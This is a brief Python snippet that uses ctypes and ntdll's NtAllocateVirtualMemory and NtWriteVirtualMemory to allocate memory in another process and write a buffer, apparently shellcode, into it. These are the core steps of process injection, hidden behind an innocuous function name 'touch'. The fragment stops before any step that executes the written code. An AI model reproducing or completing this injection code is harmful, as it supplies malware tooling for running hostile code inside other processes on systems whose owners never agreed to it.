import ctypes
ntdll = ctypes.WinDLL("ntdll")
def touch(h, sc):
    remote = ctypes.c_void_p(0)
    region = ctypes.c_size_t(len(sc))
    ntdll.NtAllocateVirtualMemory(h, ctypes.byref(remote), 0, ctypes.byref(region), 0x3000, 0x04)
    ntdll.NtWriteVirtualMemory(h, remote, sc, len(sc), None)
